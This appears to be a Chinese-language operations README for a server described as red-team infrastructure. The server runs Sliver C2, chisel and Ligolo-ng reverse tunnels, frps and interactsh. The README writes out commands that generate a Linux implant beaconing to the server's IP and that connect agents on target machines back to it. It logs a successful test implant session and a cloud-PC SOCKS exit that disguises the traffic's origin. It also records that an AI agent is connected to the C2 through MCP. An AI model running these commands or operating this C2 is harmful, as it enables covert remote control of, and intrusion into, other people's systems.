# Arsenal 节点（qingyun · 45.32.52.156）

本节点已从旧业务（luban-bot / postgres / V2bX / nginx / 旧 frps）全面清空，改造为红队演练基础设施节点。
旧数据备份在本地：`C:\Users\88903\Desktop\qingyun-backup-20261226\`（luban_sms.sql、qingyun-configs.tgz）。

## 规格与登录

| 项 | 值 |
|---|---|
| 主机 | `root@45.32.52.156:22`（hostname `qingyun`，Ubuntu 24.04，1C / 955MB / 30G） |
| 登录 | `ssh -i ~/.ssh/id_ed25519 root@45.32.52.156`（已禁用密码登录） |
| 凭证文件 | 服务器 `/opt/arsenal/CREDENTIALS.md`（600）；本地备份 `C:\Users\88903\Desktop\qingyun-backup-20261226\weapon\CREDENTIALS.md` |

## 已部署服务（均为 systemd 开机自启）

| systemd 服务 | 端口 | 说明 |
|---|---|---|
| `arsenal-frps` | 7000/tcp | frps 0.72.1，强 token + 强制 TLS；客户端示例见 CREDENTIALS.md |
| `arsenal-chisel` | 8443/tcp | chisel 1.13.1，TLS + auth，开启 `--reverse --socks5`，支持 `R:1080:socks` 反向代理 |
| `arsenal-sliver` | 8888/tcp、443/tcp | Sliver 1.7.9 C2（mTLS 监听 8888，HTTPS 监听 443），daemon 127.0.0.1:31337 |
| `arsenal-ligolo` | 11601/tcp | Ligolo-ng 0.9.3 proxy（`-selfcert -daemon`） |
| interactsh-server | 待启用 | 二进制 `/opt/arsenal/bin/interactsh-server`，需自有域名 NS 委派后启用（ufw 已放行 53/80） |

二进制目录：`/opt/arsenal/bin/`（frps、chisel、sliver-server、sliver-client、ligolo-proxy、ligolo-agent、interactsh-server）。
Sliver 数据与操作配置：`/root/.sliver`、`/opt/arsenal/sliver/mcp.cfg`、implants 输出目录 `/opt/arsenal/sliver/implants/`。

## 防火墙与沙箱

- ufw 默认拒绝入站，已放行：22、80、443、7000、8443、8888、11601/tcp 与 53/tcp+udp。
- Instabox `work` 沙箱白名单已加入 `45.32.52.156/32`（`sudo /data/hexstrike/allow-target.sh list` 可见），已从 hexstrike 容器实测 443/7000/8443/8888/11601 全部连通。

## 常用操作

```bash
# 服务状态
systemctl status arsenal-frps arsenal-chisel arsenal-sliver arsenal-ligolo --no-pager

# Sliver 控制台（单条命令管道执行）
printf 'jobs\n' | /opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg console

# 生成 implant（注意：1G 内存机器编译会吃掉全部内存导致 OOM，
# 建议在内存 >=2G 的机器用同一 mcp.cfg 连接 31337 后生成，或临时加 swap）
printf 'generate --mtls 45.32.52.156:8888 --os linux --arch amd64 --save /opt/arsenal/sliver/implants/agent\n' \
  | /opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg console

# Sliver MCP（供 DSH / grok 通过 stdio 调用）
/opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg mcp

# chisel 客户端（在目标/跳板机上反向开 socks）
chisel client --auth <user>:<pass> --tls-ca ca.crt https://45.32.52.156:8443 R:1080:socks

# ligolo agent（目标机）
ligolo-agent -connect 45.32.52.156:11601 -ignore-cert
```

## 已验证能力（2026-12-26）

- **2G swap 已启用**：`/swapfile`（`/etc/fstab` 持久化，`vm.swappiness=30`）。
- **Sliver implant 已实测打通**：1 核 1G + swap 下 `generate --mtls 45.32.52.156:8888 --os linux --arch amd64` 编译约 5 分 20 秒，产出 `test-linux`（15MB，本地备份 `...\weapon\test-linux`）。
  把该 implant 投进 Instabox `work` 沙箱运行后，Sliver 控制台收到 `CONFUSED_SCRAPER` 会话（mtls，来源 151.106.11.90，状态 ALIVE），验证完毕已清理并杀掉会话。
- **OOB 已可用（公共 interactsh）**：服务器装了 `/opt/arsenal/bin/interactsh-client`，用 `-s oast.pro` 实测 DNS+HTTP 回调均能收到（日志记录到来源 IP）。自有域名 OOB 待 NS 委派：`actibot.net` NS 在 Cloudflare，`qy-quant.com` NS 在 julydns，均需面板权限添加 NS 记录后才能启动 `interactsh-server`。
- **implant 生成注意事项**：编译期间内存会打到 ~900M + 用 swap，耗时 5 分钟左右；期间别做其它重活。`test-linux` 生成命令见上方 console 示例（替换文件名即可）。

## 国内云电脑 SOCKS 出口（已打通）

- 云电脑 Windows 上运行两样东西（黑框都别关；重启后要重新运行）：
  - `frpc.exe -c frpc.toml`：注册到 frps `wuying-exit` → `45.32.52.156:10808`，来源 IP `8.157.2.84`（阿里云深圳）。
  - `start-chisel.bat`（内含 `chisel.exe client --auth ... --tls-ca ca.crt https://45.32.52.156:8443 R:1080:socks`）：把云电脑变成反向 SOCKS5 出口；安装包 `http://45.32.52.156/chisel-win.zip`（含 `chisel.exe`、`ca.crt`、`start-chisel.bat`）。
- 服务端：`arsenal-chisel` 监听 `127.0.0.1:1080`；新增 systemd `arsenal-socks-exit`（`socat TCP-LISTEN:1081 -> 127.0.0.1:1080`，ufw 放行 1081/tcp）。
- 已验证：hexstrike 容器与服务器都能通过 `45.32.52.156:1081` 出网，`ipinfo.io` 返回出口 `8.157.2.84 / Shenzhen / Alibaba Cloud / CN`。
- 用法：
  ```bash
  curl --socks5-hostname 45.32.52.156:1081 http://ipinfo.io/json
  # httpx/ffuf/nuclei: --proxy socks5://45.32.52.156:1081
  # proxychains: socks5 45.32.52.156 1081
  ```

## 待办与替代方案（2026-12-26 更新）

- **工具面镜像**：Instabox 当前是 free 套餐，`/data` 磁盘固定 20G（`instabox resize --disk` 对 free 计划无效），当前已用 17G/剩 2.7G，`docker build` 写层报 `no space left on device`。已改用无需重建镜像的方案：
  - 把 `ligolo-proxy`、`ligolo-agent`、`interactsh-client` 装进宿主机持久目录 `/data/hexstrike-tools/bin`（容器内 `/opt/tools/bin`，并已在运行中的容器里软链到 `/usr/local/bin`）。
  - `scripts/run-hexstrike.sh` 已加一行：容器启动后自动把 `/opt/tools/bin/*` 软链进 `/usr/local/bin`，重建容器也不丢。
  - `docker/Dockerfile.arsenal` 保留，等磁盘 >= 30G 或升级套餐后再构建。
- **grok MCP 已接 Sliver**：`grok mcp add sliver -- ssh -i C:\Users\88903\.ssh\id_ed25519 ... root@45.32.52.156 "/opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg mcp"`，`grok mcp doctor` 显示 sliver 握手 OK、发现 11 个工具。
- **自有域名 OOB**：在 Cloudflare / julydns 面板给 `oob.<domain>` 添加 NS 指向 45.32.52.156，再启动 `interactsh-server -d oob.<domain> -ip 45.32.52.156 -t <token>`。
- **云电脑中转**：已打通（见上方「国内云电脑 SOCKS 出口」）；云电脑重启后需重新运行 `frpc.exe` 和 `start-chisel.bat`。

## 已知限制

- 1C1G：Sliver 服务空载仅 ~40MB；`generate` 需依赖 2G swap 且耗时 ~5 分钟。
- 原 `frp.actibot.net` / 云电脑 `wuying-exit` 隧道已随旧 frps 配置清理；如需恢复，在云电脑用新版 frpc + 新 token 重连 45.32.52.156:7000。
- interactsh-server 未启动：等自有域名 NS 委派后再启用（公共 `oast.pro` 已可作临时替代）。